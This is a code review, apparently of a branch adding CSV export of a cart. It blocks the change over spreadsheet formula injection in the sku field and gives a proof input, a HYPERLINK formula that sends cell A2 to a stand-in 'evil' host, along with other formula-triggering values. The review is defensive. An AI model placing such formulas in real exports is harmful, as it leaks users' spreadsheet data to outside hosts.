**Review: not valid, 1 blocking**
B1. Neutralise spreadsheet formulas in the sku field
  Proof: `c=Cart(); c.add('=HYPERLINK("http://evil/?"&A2,"x")',100,1); export_csv(c)` at 23ca070 (clean archive of nf-6): the sku cell should be inert text, got the line `"=HYPERLINK(""http://evil/?""&A2,""x"")",100,1,100`. `@SUM(1+1)` and `-2+3` are written unchanged too.
  Actor: a merchant types the sku (ticket: "free text typed by merchants"); finance opens the file in a spreadsheet (ticket), which evaluates the cell as a formula (data exfiltration, link injection).
  Expected: a sku field whose first character is `=`, `+`, `-`, `@`, tab or CR is written as text (for example prefixed with `'`), then quoted per RFC 4180 as before. The class covers every sku, whatever path built the cart. Numeric columns are untouched, and the acceptance examples (`a`, `x,y`, `say "hi"`) stay exact.
Non-blocking (max 3, one line each):
- The author flagged this risk and left it as "ask finance", but the ticket already says the file goes to a spreadsheet, so it is not optional.
- The diff includes tracked `__pycache__/*.pyc` changes, which is noise outside the scope.
- No test covers an empty sku or an embedded `\r\n`; both export correctly when I try them.
Pre-existing (information, max 2): `Cart.from_dict` does not validate price or qty, so a bad saved session exports as given.
Tried: `./scripts/check` on a clean archive of nf-6 (10 tests, OK). I fuzzed skus with commas, quotes, `\n`, `\r`, `\r\n` and accents, and exports parse back with `csv.reader`. Carts built by add, merge, from_dict and load_cart give the same output in cart order. An empty cart gives the header only.
